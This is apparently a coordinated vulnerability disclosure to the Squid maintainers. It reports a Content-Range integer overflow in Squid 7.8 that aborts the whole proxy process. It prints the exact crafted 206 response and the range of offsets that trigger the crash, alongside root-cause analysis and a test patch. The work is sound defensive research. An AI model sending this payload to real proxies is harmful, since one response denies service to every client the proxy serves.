# Proxy process termination via a crafted Content-Range offset in Squid 7.8

**Private disclosure to the Squid security team — 2026-11-11**

**Researcher:** Xinyu.Su — Information Engineering University, Zhengzhou, China
**Contact:** xinyu.su@zut.edu.cn
**Status:** private disclosure copy
**Suggested channel:** `squid-bugs@lists.squid-cache.org` (closed list, per the project SECURITY.md)

---

## 1. Summary

Squid 7.8 (released 2026-10-28, the latest stable release at the time of this
research) and the current upstream `master` terminate the entire proxy process
with `SIGABRT` when an upstream server answers with a `206 Partial Content`
response whose `Content-Range` first-byte-pos lies within a few thousand bytes
of `INT64_MAX`.

Squid 7.8 shipped a hardening change described in its ChangeLog as
"HTTP(S): Reject Range and Content-Range with INT64_MAX last-pos". That change
rejects exactly one value — `last-pos == INT64_MAX` — to prevent the
`last_pos + 1` overflow inside the header parser. It does **not** bound
`spec.offset`. A near-`INT64_MAX` offset is accepted by the parser and later
reaches `StoreEntry::write()`, which unconditionally adds the reply header size
to it. That addition overflows `int64_t`, produces a negative store offset, and
trips one of two assertions. The result is a deterministic, unauthenticated
denial of service for every client served by that Squid process.

The defect was confirmed on two independently built real binaries: an
ASan/UBSan-instrumented build and a plain production-style build with no
sanitizers and no `--enable-debug`. A minimal three-line parser bound removes
the crash in a controlled A/B test with no regression on legitimate `206`
responses.

---

## 2. Affected versions and tested builds

| Item | Detail |
|---|---|
| Source | Squid 7.8 (`squid-7.8.tar.bz2`), 1,404 C/C++ files, 268,646 lines |
| Release date | 2026-10-28 (latest stable on 2026-11-11) |
| Upstream `master` | Same parser guard and same unchecked addition (source reviewed 2026-11-11) |
| Build A | clang, `-g -O1 -fsanitize=address,undefined`, `--enable-debug` |
| Build B | clang, `-g -O1`, **no** sanitizers, **no** `--enable-debug` |
| Build C | Build A plus the verification patch described in §5 |

Only 7.8 was executed. Earlier releases were not built or tested, so no claim
is made about them; note, however, that the 7.8 change did not introduce the
overflow, it only closed one specific value.

---

## 3. Root cause

### 3.1 The 7.8 hardening and what it does not cover

`src/HttpHdrContRange.cc`, `httpHdrRangeRespSpecParseInit()`:

```c
int64_t last_pos;

if (!httpHeaderParseOffset(p, &last_pos))
    return 0;

if (last_pos < spec->offset) {
    debugs(68, 2, "invalid (negative last-byte-pos) resp-range-spec near: '" << field << "'");
    return 0;
}

// prevent `last_pos + 1` overflows
if (last_pos == std::numeric_limits<decltype(last_pos)>::max()) {
    debugs(68, 2, "unsupported (last-byte-pos too large) resp-range-spec near: '" << field << "'");
    return 0;
}

spec->length = size_diff(last_pos + 1, spec->offset);
```

The guard is an equality test against the maximum value. `last-pos =
INT64_MAX - 1` is accepted, and with `first-pos == last-pos` the parser
produces `spec.offset = 9223372036854775806`, `spec.length = 1`.

The remaining consistency check in `httpHdrContRangeParseInit()` does not
reject this either:

```c
else if (known_spec(range->spec.length) &&
         range->elength < (range->spec.offset + range->spec.length)) {
    debugs(68, 2, "invalid (range is outside entity-length) ...");
    return 0;
}
```

With `entity-length = INT64_MAX` (or `*`), the comparison passes. No upper
bound is applied to `spec.offset` itself.

### 3.2 The unchecked addition

`src/store.cc:787`, `StoreEntry::write()`:

```c
void
StoreEntry::write (StoreIOBuffer writeBuffer)
{
    assert(mem_obj != nullptr);
    /* This assert will change when we teach the store to update */
    assert(store_status == STORE_PENDING);

    // XXX: caller uses content offset, but we also store headers
    writeBuffer.offset += mem_obj->baseReply().hdr_sz;      // <-- line 787
    ...
    mem_obj->write(writeBuffer);
```

`writeBuffer.offset` is the content offset derived from the `Content-Range`
first-byte-pos. `hdr_sz` is the size of the stored reply headers (152 bytes in
the reproduction below). There is no overflow check, `numeric_limits` check,
`Must()` call, or bound of any kind before the addition. UBSan reports:

```
store.cc:787:24: runtime error: signed integer overflow:
  9223372036854775806 + 152 cannot be represented in type 'int64_t' (aka 'long')
```

This is undefined behaviour on a signed 64-bit integer, and the wrapped value
is negative.

### 3.3 Downstream assertions

The negative offset propagates into the in-memory store and trips one of two
assertions, depending on how close to `INT64_MAX` the value is:

* `src/stmem.cc:262`, `mem_hdr::unionNotEmpty()`:
  `assert (candidate.offset >= 0);`
* `src/stmem.cc:190`, `mem_hdr::copy()`:
  `assert(target.range().end > target.range().start);`

Squid does **not** use the libc assertion semantics here. `compat/assert.h`
defines `assert(EX)` as a no-op only when `PURIFY` or `NODEBUG` is set;
otherwise it calls `xassert()`, which logs `FATAL: assertion failed` and
aborts. Ordinary release builds therefore keep these assertions active. This
was confirmed directly on Build B (§4.6).

---

## 4. Reproduction and measured evidence

### 4.1 Test environment

All work was performed on an authorised research host. Squid was built from the
unmodified release tarball. A minimal local origin server on `127.0.0.1`
returns one fully controlled response; a client connects to the proxy on
`127.0.0.1` and issues one ordinary forward-proxy `GET`. No external host or
third-party service was contacted. Each case starts a fresh Squid process, so a
fatal abort cannot be masked by a shared daemon.

### 4.2 Exact wire payload

Upstream origin response (attacker-controlled bytes):

```
HTTP/1.1 206 Partial Content\r\n
Content-Range: bytes 9223372036854775806-9223372036854775806/9223372036854775807\r\n
Content-Type: text/plain\r\n
Connection: close\r\n
Content-Length: 4\r\n
\r\n
ABCD
```

Client request through the proxy:

```
GET http://127.0.0.1:8090/r/0 HTTP/1.1\r\n
Host: 127.0.0.1\r\n
Connection: close\r\n
\r\n
```

Observed on the unmodified binary:

```
FATAL: assertion failed: stmem.cc:262: "candidate.offset >= 0"
Squid Cache (Version 7.8): Terminated abnormally.
exit status: -6 (SIGABRT)
```

### 4.3 Controlled A/B matrix (Build A, unmodified)

| # | Content-Range | Result |
|---|---|---|
| 1 | *(absent)*, `200 OK` | SURVIVED, `HTTP/1.1 200 OK` |
| 2 | `bytes 0-3/4`, `206` | SURVIVED, `HTTP/1.1 206` |
| 3 | `bytes 100-103/1000`, `206` | SURVIVED, `HTTP/1.1 206` |
| 4 | `bytes 0-9223372036854775807/9223372036854775807` | SURVIVED (rejected by the 7.8 guard) |
| 5 | `bytes 9223372036854775806-…806/…807` | **PROCESS_TERMINATED**, `stmem.cc:262` |
| 6 | `bytes 9223372036854775805-…805/…807` | **PROCESS_TERMINATED**, `stmem.cc:262` |
| 7 | `INT64_MAX-50` | **PROCESS_TERMINATED**, `stmem.cc:262` |
| 8 | `INT64_MAX-151` | **PROCESS_TERMINATED**, `stmem.cc:262` |
| 9 | `INT64_MAX-152` | **PROCESS_TERMINATED**, `stmem.cc:262` |
| 10 | `INT64_MAX-200` | **PROCESS_TERMINATED**, `stmem.cc:190` |
| 11 | `INT64_MAX-1000` | **PROCESS_TERMINATED**, `stmem.cc:190` |
| 12 | `bytes 9223372036854775806-0/…` (last < first) | SURVIVED (rejected by parser) |

All five terminating cases in rows 5–9 also produced the UBSan
`store.cc:787` signed-integer-overflow report; the two cases in rows 10–11
aborted on `stmem.cc:190` without a UBSan report. The five control cases
(rows 1–4 and 12) produced no sanitizer report and no assertion.

### 4.4 Trigger window and preconditions

Additional measurements on the unmodified binary:

| Variant | Result |
|---|---|
| `INT64_MAX-1500`, `-2000`, `-3000` | **PROCESS_TERMINATED**, `stmem.cc:190` |
| `INT64_MAX-5000`, `-8000`, `-10000` | SURVIVED |
| `INT64_MAX-10^6`, `-10^9`, `INT64_MAX/2` | SURVIVED |
| Same header on `200 OK` | SURVIVED |
| Same header on `416 Requested Range Not Satisfiable` | SURVIVED |
| `entity-length = *` (`bytes …806-…806/*`) | **PROCESS_TERMINATED**, `stmem.cc:262` |

The fatal window is therefore a contiguous band of several thousand 64-bit
values immediately below `INT64_MAX`, not a single edge value. The response
status must be `206 Partial Content`; `entity-length` may be numeric or `*`.

### 4.5 Sanitizer evidence

With `UBSAN_OPTIONS=halt_on_error=0`, UBSan only reports; it does not abort.
The process termination is caused by Squid's own `xassert()`. The ASan build
produced **no** AddressSanitizer report — no heap-buffer-overflow, no
use-after-free, no OOB write. This is an integer-overflow-driven abort, not an
observed memory-corruption primitive.

### 4.6 Non-instrumented production build (Build B)

A second build with `CFLAGS=-g -O1`, no sanitizers and no `--enable-debug`
was compiled and installed independently:

| Case | Result |
|---|---|
| `bytes 0-3/4` | SURVIVED |
| `bytes 0-9223372036854775807/…` | SURVIVED |
| `bytes …806-…806/…807` | **PROCESS_TERMINATED**, `stmem.cc:262`, rc = -6 |
| `INT64_MAX-1000` | **PROCESS_TERMINATED**, `stmem.cc:190`, rc = -6 |

This excludes sanitizers and debug flags as the cause of the abort.

### 4.7 Default caching policy

The reproduction config initially used `cache deny all` to keep the test small.
Re-running with that directive removed, i.e. with Squid's default caching
policy, on both Build A and Build B:

| Case | Result |
|---|---|
| `bytes 0-3/4` | SURVIVED |
| `bytes …806-…806/…807` (Build A) | **PROCESS_TERMINATED**, `stmem.cc:262` |
| `bytes …806-…806/…807` (Build B) | **PROCESS_TERMINATED**, `stmem.cc:262` |

`StoreEntry::write()` is on the ordinary forwarded-response path, so no
special cache configuration is required.

### 4.8 Patch verification (controlled A/B)

A verification patch was applied to a pristine copy of
`src/HttpHdrContRange.cc`, Build A was rebuilt incrementally, and the **entire**
12-case matrix from §4.3 was replayed against the patched binary:

| Binary | Controls | Trigger values | Result |
|---|---|---|---|
| Unmodified (§4.3) | 4 / 4 SURVIVED | 7 / 7 PROCESS_TERMINATED | reproducible |
| Patched (Build C) | 5 / 5 SURVIVED | 7 / 7 SURVIVED | **0 assertions, 0 integer-overflow reports** |

All legitimate `206` responses still returned `HTTP/1.1 206 Partial Content`
with the patched binary. The pristine source was then restored and rebuilt;
re-running the trigger value on the restored binary reproduced the abort again,
closing the loop.

---

## 5. Proposed fix

The immediate defect is the unchecked `int64_t` addition in
`StoreEntry::write()`. A complete fix should guarantee that no caller can pass
a content offset whose sum with `hdr_sz` (and with subsequent range arithmetic)
can overflow. Two options:

1. **Validate at parse time** (used in the verification patch in §4.8): reject
   `Content-Range` offsets so close to `INT64_MAX` that downstream additions
   cannot be represented. No real HTTP response header is anywhere near this
   size, so a conservative bound is safe.
2. **Validate at the store boundary**: check
   `writeBuffer.offset <= INT64_MAX - hdr_sz` before the addition in
   `store.cc:787`, and reject the response rather than writing a corrupted
   store offset. Also review the range arithmetic that leads to the
   `stmem.cc:190` assertion.

Verification patch applied in `httpHdrContRangeParseInit()`:

```diff
     // reject unsatisfied-range and such; we only use well-defined ranges today
     if (!known_spec(range->spec.offset) || !known_spec(range->spec.length)) {
         debugs(68, 2, "unwanted content-range-spec near: '" << str << "'");
         return 0;
     }
+
+    // StoreEntry::write() adds the reply header size to spec.offset and
+    // downstream range math adds further deltas. Reject offsets near
+    // INT64_MAX so none of those additions can overflow.
+    if (range->spec.offset > std::numeric_limits<int64_t>::max() - 65536) {
+        debugs(68, 2, "unsupported (content offset too large) content-range-spec near: '" << str << "'");
+        return 0;
+    }
```

This is a minimal bound intended to prove the root cause, not a proposal for
the final upstream patch; maintainers may prefer a fix at the store boundary
or a stricter validation of `Content-Range` against the actual entity length.

---

## 6. Attacker model — what is and is not proven

**Attacker capability.** The attacker controls an origin server (or any origin
a client can be induced to visit) and returns a single crafted response header.
In a forward-proxy deployment the attacker needs no credentials: one client
`GET` for an attacker-hosted URL is enough for Squid to fetch the response and
abort. In a reverse-proxy / acceleration deployment, a malicious or
compromised backend can do the same. No authentication, no unusual
`squid.conf` option, no request smuggling, and no client-side header
manipulation is required.

**Impact.** The Squid worker process exits. Because Squid serves many clients
from one process, a single response denies service to all of them until the
service is restarted; repeated responses can keep it down.

**Explicitly not proven:**

* remote code execution;
* heap corruption, out-of-bounds write, or use-after-free (ASan reported none);
* information disclosure;
* exploitability of the signed overflow beyond the observed abort.

The measured impact is process termination (availability) only. This report
deliberately does not claim otherwise.

---

## 7. Deduplication

* **Squid 7.8 ChangeLog**, "HTTP(S): Reject Range and Content-Range with
  INT64_MAX last-pos": this is the exact hardening the reported value bypasses.
  The rejected value is `last-pos == INT64_MAX`; the reported value is
  `INT64_MAX - 1` and below. The 7.8 diff in `HttpHdrRange.cc` and
  `HttpHdrContRange.cc` adds only the single equality check shown in §3.1.
* **Upstream `master`** (reviewed 2026-11-11): `HttpHdrContRange.cc` still has
  only that equality check, and `store.cc` still contains the unconditional
  `writeBuffer.offset += mem_obj->baseReply().hdr_sz;`. Not fixed upstream.
* **Squid security advisories**: the project's official advisory list and the
  2026 GitHub Security Advisories (SQUID-2026:1 through :8) contain no entry
  for a Range / Content-Range integer overflow or an assertion failure in
  `stmem.cc` / `store.cc`. The 7.8 Range change has no associated advisory.
* **Historical Bug 4977** (2019, `stmem.cc:98` "lowestOffset() <=
  target_offset"): a different assertion in `freeDataUpto()`, triggered by
  adapting `Content-Range` values during cache updates. It does not involve
  the `offset + hdr_sz` signed overflow described here, and the guard added in
  7.8 does not address it.
* **SQUID-2026:5** (cache digest memory corruption) and **SQUID-2026:4** (FTP
  gateway memory disclosure) are unrelated components.

Reporting channel: the project SECURITY.md directs security-sensitive reports
to the closed `squid-bugs@lists.squid-cache.org` mailing list; GHSA advisories
are published from that process.

---

## 8. Impact assessment (for maintainer review)

```
Title:    Squid proxy process termination via crafted Content-Range offset
CWE:      CWE-190 (Integer Overflow or Wraparound) [primary]
          CWE-617 (Reachable Assertion) [secondary]
          CWE-1284 (Improper Validation of Specified Quantity in Input)
CVSS v3.1: AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H  = 7.5 (High)
Vector:   Network, low complexity, no privileges, no user interaction,
          availability impact only.
Affected: Squid 7.8 (tested); upstream master (source review).
Discoverer: Xinyu.Su — Information Engineering University, Zhengzhou, China
Reproducer: available on request
```

The CVE decision is left entirely to the maintainers / CNA. No identifier has
been requested or assigned by the researcher, and no PoC has been published.

---

## 9. Coordinated disclosure

This report is being sent privately to the Squid security team. No public
issue, mailing-list post, exploit code or raw fuzz log has been published. A
coordinated disclosure date is requested from the maintainers; a 90-day
coordination window is only a generic suggestion and does not constrain the
project's process. Any CVE identifier should be allocated through the project's
normal channel after impact is confirmed.

---

## 10. Scope and limitations of this research

* Only the authorised research host, stock upstream release sources, and
  locally built binaries were used; no external host or third-party online
  service was scanned or attacked.
* Only Squid 7.8 was executed. Behaviour of other releases is inferred from
  source review alone and is not claimed as tested.
* The negative results are kept: no ASan memory error, no RCE, no heap
  corruption, and no information disclosure were observed. The finding is a
  deterministic remote denial of service.
* Reproducer scripts and raw evidence logs are available on request and are
  not attached to this public-facing draft.
